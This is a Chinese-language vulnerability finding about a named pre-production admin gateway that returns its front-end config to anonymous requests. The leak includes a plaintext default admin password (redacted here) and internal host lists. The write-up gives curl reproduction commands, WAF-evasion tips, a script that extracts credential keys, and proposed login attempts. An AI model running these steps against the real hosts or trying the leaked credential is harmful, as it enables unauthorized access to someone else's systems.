# 预发布管理网关 /$gaea/js-conf 匿名泄露明文管理默认口令

## 结论

预发布教育管理网关 `edu-admin-gateway.beta.101.com`（43.132.195.205，Spring + com.nd.gaea 栈，
Kong 前置）对**完全匿名**请求直接 200 返回约 1.2KB 的前端运行时配置 `gaea_js_config`，其中：

- `manage.defaultPwd.<region>` —— **明文管理默认口令**（本次命中 `isJapan` 区域；值形如
  「3 位字母 + 6 位数字」的厂商通用弱口令，正文按凭据脱敏）；
- `cs.service.name` = `preproduction_content_admin_cs`、`cs.service.url.https` =
  `https://betacs.<内网域>` —— 内容管理服务坐标；
- `env` = `preproduction`、`edu-admin.api.url`、`uc.sdk.uri` 等管理/认证网关地址。

同机 `GET /` → 200 / 161B「Welcome Edu Admin」，证明这是活的业务实例，不是默认路由。
同族管理服务 `edu-admin-service.beta.101.com` 的同一端点匿名返回 **123,736B 全量预发布环境配置
（659 个内部主机）**，说明这是 gaea 前端配置系统性的未授权暴露，不是单机配置失误。

定级 **info-expose / medium**：已确证「明文管理默认口令 + 内部管理面坐标」可被匿名读取，
属可升级凭据暴露；但任务护栏禁止真实登录，**该默认口令实际对应哪个管理端、能否登录未验证**，
利用性为推断，勿当结论。

## 前置条件

- 出口能访问 `43.132.195.205:443`（普通公网出口即可）。
- 本机若有 mitm / 企业代理必须 `--noproxy '*'`；否则 CONNECT 隧道常见 502 或空包（假阴性）。
- 用 `--resolve <host>:443:<ip>` 钉 IP，SNI 保持为 Host。
- 无需 Authorization / Cookie / 任何凭据；只发 GET、只读、请求间隔 ≥4s（前置阿里云 WAF 会因频率返 410/405）。

## 复现

```bash
H=edu-admin-gateway.beta.101.com
IP=43.132.195.205

# 1) 判活
curl -sk --noproxy '*' -m 20 --resolve "$H:443:$IP" \
  "https://$H/" -w '\n%{http_code} %{size_download}\n'
#   本例：200 / 161B  <title>Welcome Edu Admin</title>

# 2) 主判据：匿名读 gaea 运行时配置（$ 用单引号包住）
curl -sk --noproxy '*' -m 20 --resolve "$H:443:$IP" \
  "https://$H/\$gaea/js-conf" -o jsconf.js -w '%{http_code} %{size_download}\n'
#   本例：200 / 1265B
#   var gaea_js_config = {
#     "edu-admin.api.url":"https://edu-admin-api.beta.101.com",
#     "cs.service.name":"preproduction_content_admin_cs",
#     "cs.service.url.https":"https://betacs.101.com",
#     "env":"preproduction",
#     "manage.defaultPwd.isJapan":"<REDACTED>",
#     "uc.sdk.uri":"https://uc-gateway.beta.101.com/", ... };

# 3) 自动挑凭据类键
python3 - <<'PY'
import json,re
s=open('jsconf.js',encoding='utf-8',errors='ignore').read()
d=json.loads(re.search(r'\{.*\}',s,re.S).group(0))
print('keys',len(d))
for k,v in d.items():
    if re.search(r'pwd|passw|secret|token|key|cred',k,re.I):
        print(k,'=',v)
PY

# 4) 横向确认（同族管理服务）
curl -sk --noproxy '*' -m 20 --resolve edu-admin-service.beta.101.com:443:$IP \
  "https://edu-admin-service.beta.101.com/\$gaea/js-conf" -o jsconf_big.js -w '%{http_code} %{size_download}\n'
#   本例：200 / 123736B；解析后 659 个内部 *.beta.101.com / *.beta.cn.ndhy.com 主机
```

## 判据

1. `GET /$gaea/js-conf` 零凭据返回 200，body 以 `var gaea_js_config = {` 开头且可被 JSON 解析；
2. 解析结果中存在 `manage.defaultPwd.*` / `*password*` / `*secret*` 等键，**且值为明文**
   ⇒ 从「拓扑泄露」升级为「凭据暴露」；
3. 同族 ≥2 台主机在同一端点命中（本例 gateway 1.2KB 小配置 + service 123KB 大配置）
   ⇒ 判为配置系统级缺陷，不是单机个例。

## 常见失败原因

1. 走了平台/企业 CONNECT 代理 → 502 / 0 字节，假阴性。
2. 忘记 `--resolve` 或改了 SNI → 落到 Kong 默认路由，返回
   `103B {"message":"no Route matched with those values"}`。
3. `$gaea` 的 `$` 未转义被 shell 吃掉 → 请求退化成 `//gaea/js-conf` 或空路径。
4. 请求过密 → 前置阿里云 WAF 返 410/405 并丢弃 Host；降到 ≥4s、只用 GET。
5. 打的是生产域名 → 生产通常不吐 js-conf，别据此判不存在。

## 危害边界与升级方向

- 已达成：匿名读取明文管理默认口令 + 内容/管理/UC 网关坐标 + 预发布全量内部主机清单
  （解析面 / 凭据面，medium）。
- **未达成**：因任务护栏禁止真实登录，未验证该默认口令可登录哪个管理端；未取得后台、
  未命令执行、未读写数据库。
- 后续升级（推断，需另行授权）：用 `edu-admin.api.url` / `manage.defaultPwd.*` 去匹配同域
  管理前端的登录接口，做 **1~2 次** 单点验证（不要字典喷洒，避免锁定与噪声）；或按 id=672
  的 uc-gateway 匿名面口径测该管理面的 SDP 准入。
- 证伪条件：若该路径需要任何认证，或响应中不再含 `manage.defaultPwd` 键，则本结论不成立。

## 与既有条目的关系

- id=721：`*.beta.cn.ndhy.com` 第三方登录/代理主机族在 118.196.14.93 的边缘上匿名回栈 +
  `/$gaea/js-conf` 119KB 泄露，其中把 `edu-admin-gateway` 只当作配置里的**坐标**提到；
  本条是**该网关主机自身**在 43.132.195.205 上直接把明文管理默认口令吐出来，属新主机 + 新泄露类型
  （凭据面，而非纯拓扑面），不重复。
- id=714：`lndangjian.beta.101.com` 的异常回栈（low），与本条端点、泄露内容均不同。
